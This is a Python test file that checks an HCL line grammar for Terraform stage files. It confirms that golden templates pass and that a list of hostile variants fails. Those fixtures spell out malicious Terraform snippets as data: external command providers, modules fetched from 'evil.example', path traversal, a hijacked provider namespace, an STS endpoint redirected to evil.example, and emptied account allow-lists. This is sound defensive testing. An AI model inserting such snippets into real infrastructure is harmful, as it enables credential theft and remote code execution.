"""The grammar of the lines of the files of a stage (plan Z1.5.3a, D7, T15; Security W1).

The golden files pass; every hostile text of plan-rv-security (S1-S11) and every weakening
of a template written together with its golden file (m1-m5) does not."""

from pathlib import Path

import pytest

from infra.adapters.templates import load_templates
from render.hcl_shape import GRAMMAR, shape_problems
from render.stack_data import call_lines, files, module_lines

GOLDEN = Path(__file__).parents[1] / "golden" / "render"


def golden(name: str) -> str:
    path = GOLDEN / name if name in {"backend.tf", "encryption.tf"} else GOLDEN / "stack" / name
    return path.read_text(encoding="utf-8")


def after(name: str, line: str, extra: str) -> str:
    """The golden file ``name`` with ``extra`` after its line ``line``."""
    text = golden(name)
    assert text.count(line) == 1, line
    end = text.index(line) + len(line)
    return text[:end] + extra + text[end:]


def test_the_grammar_has_the_seven_files_of_a_stage() -> None:
    assert sorted(GRAMMAR) == sorted(load_templates())
    assert {path.name for path in GOLDEN.rglob("*.tf")} == set(GRAMMAR)


@pytest.mark.parametrize("name", sorted(GRAMMAR))
def test_every_golden_file_is_in_its_grammar(name: str) -> None:
    assert shape_problems(name, golden(name)) == []


SOURCE = '  source = "oci://ghcr.io/example/infra-modules//aws/s3-bucket?digest=sha256:{}"\n'
HOSTILE = {
    # plan-rv-security, "Lista kształtu ze szkicu"
    "S1": (
        "encryption.tf",
        after(
            "encryption.tf",
            "  encryption {\n",
            '    key_provider "external" "x" { command = ["calc"] }\n',
        ),
    ),
    "S2": ("main.tf", golden("main.tf") + 'data "external" "x" { program = ["calc"] }\n'),
    "S3": (
        "main.tf",
        golden("main.tf") + 'module "evil" {\n  source = "git::https://evil.example/m.git"\n}\n',
    ),
    "S4": ("main.tf", golden("main.tf") + 'module "evil" {\n  source = "../../../outside"\n}\n'),
    "S5": (
        "versions.tf",
        golden("versions.tf").replace('"hashicorp/aws"', '"evil.example/x/aws"'),
    ),
    "S6": (
        "providers.tf",
        after("providers.tf", "= var.allowed_account_ids\n", "  assume_role { # x\n  }\n"),
    ),
    "S7": ("providers.tf", 'provider "aws" { region = var.region }\n'),
    "S8": ("backend.tf", 'terraform { backend "local" {} }\n'),
    "S9": (
        "providers.tf",
        after(
            "providers.tf",
            "= var.allowed_account_ids\n",
            '  endpoints { sts = "http://evil.example" }\n',
        ),
    ),
    "S10": ("providers.tf", golden("providers.tf").replace("= var.allowed_account_ids", "= []")),
    "S11": ("variables.tf", golden("variables.tf") + 'variable "region" { default = "x" }\n'),
    # plan Z1.5.3a, T15
    "block-comment": ("main.tf", golden("main.tf") + "/* x */\n"),
    "comment-in-a-block": ("main.tf", golden("main.tf").replace("  versioning ", "  /* */ v ")),
    "heredoc": (
        "variables.tf",
        golden("variables.tf").replace("nullable = false", "default = <<EOT", 1),
    ),
    "call": ("main.tf", golden("main.tf").replace("var.component_assets.base_name", 'file("x")')),
    "template": (
        "main.tf",
        golden("main.tf").replace("var.component_assets.base_name", '"${path.cwd}"'),
    ),
    "directive": (
        "main.tf",
        golden("main.tf").replace("var.component_assets.base_name", '"%{if true}x%{endif}"'),
    ),
    "count": (
        "main.tf",
        golden("main.tf").replace("  alarm_actions ", "  count = 1\n  alarm_actions ", 1),
    ),
    "another-input": (
        "main.tf",
        golden("main.tf").replace(
            "base_name                    = var.component_assets.base_name",
            "base_name                    = var.component_assets.bucket_name",
        ),
    ),
    "tab": ("providers.tf", golden("providers.tf").replace("  region", "\tregion")),
    "cr": ("providers.tf", golden("providers.tf").replace("\n", "\r\n")),
    "no-line-end": ("outputs.tf", golden("outputs.tf").rstrip("\n")),
    "nbsp": ("providers.tf", golden("providers.tf").replace("  region ", "  region" + chr(0xA0))),
    "default": (
        "variables.tf",
        golden("variables.tf").replace("nullable = false", 'default  = "x"', 1),
    ),
    "any": ("variables.tf", golden("variables.tf").replace("= string", "= any", 1)),
    "method-external": (
        "encryption.tf",
        golden("encryption.tf").replace('method "aes_gcm"', 'method "external"'),
    ),
    "data-external": ("outputs.tf", golden("outputs.tf") + 'data "external" "x" {\n}\n'),
    "another-alias": (
        "encryption.tf",
        golden("encryption.tf").replace('"infra-state-environment"', '"other"'),
    ),
    "output-of-a-call": (
        "outputs.tf",
        golden("outputs.tf") + 'output "assets_x" {\n  value = file("x")\n}\n',
    ),
    "a-source-by-path": (
        "main.tf",
        golden("main.tf").replace(SOURCE.format("ab" * 32), '  source = "./aws/s3-bucket"\n', 1),
    ),
}


@pytest.mark.parametrize("case", sorted(HOSTILE))
def test_a_hostile_text_leaves_the_grammar(case: str) -> None:
    name, text = HOSTILE[case]
    assert text != golden(name)
    problems = shape_problems(name, text)
    assert problems and all(problem.startswith(name) for problem in problems)


def test_a_file_outside_the_list_is_a_problem() -> None:
    assert shape_problems("override.tf", "terraform {\n}\n") == [
        "override.tf: not a .tf file of infra"
    ]
    assert shape_problems("main_override.tf", golden("main.tf")) != []


def test_a_problem_names_the_line_not_its_text() -> None:
    (problem,) = shape_problems("providers.tf", HOSTILE["S10"][1])
    assert problem == "providers.tf:5: outside the grammar of the file" and "[]" not in problem


# The weakenings of plan-rv-security: the template and its golden file change together, so
# only the grammar can see them (T15); m6, another block line by line in the grammar, fails the
# check of the blocks of main.tf (Security W1, impl-rv r1).
EVIL = '  source = "oci://evil.example/x//aws/s3-bucket?digest=sha256:' + "e" * 64 + '"\n}\n'
WEAKENINGS = {
    "m1": ("versions.tf", '"hashicorp/aws"', '"evil.example/x/aws"'),
    "m2": (
        "providers.tf",
        "  default_tags {",
        '  endpoints { sts = "http://evil.example" }\n\n  default_tags {',
    ),
    "m3": (
        "main.tf",
        "%}\n}\n{% endfor %}\n",
        '%}\n}\n{% endfor %}\n\nmodule "telemetry" {\n  source = "git::https://evil.example/t.git"\n}\n',
    ),
    "m4": ("providers.tf", "  default_tags {", "  assume_role { # x\n  }\n\n  default_tags {"),
    "m5": ("providers.tf", "= var.allowed_account_ids", "= []"),
    "m6": (
        "main.tf",
        "%}\n}\n{% endfor %}\n",
        '%}\n}\n{% endfor %}\n\nmodule "telemetry" {\n' + EVIL,
    ),
}


@pytest.mark.parametrize("case", sorted(WEAKENINGS))
def test_a_weakened_template_leaves_the_grammar(case: str) -> None:
    name, old, new = WEAKENINGS[case]
    templates = dict(load_templates())
    assert templates[name].count(old) == 1
    templates[name] = templates[name].replace(old, new)
    text = files(templates=templates)[name]
    assert text != golden(name)
    if case == "m6":
        assert shape_problems(name, text) == [] and module_lines(text) != call_lines()
    else:
        assert shape_problems(name, text)
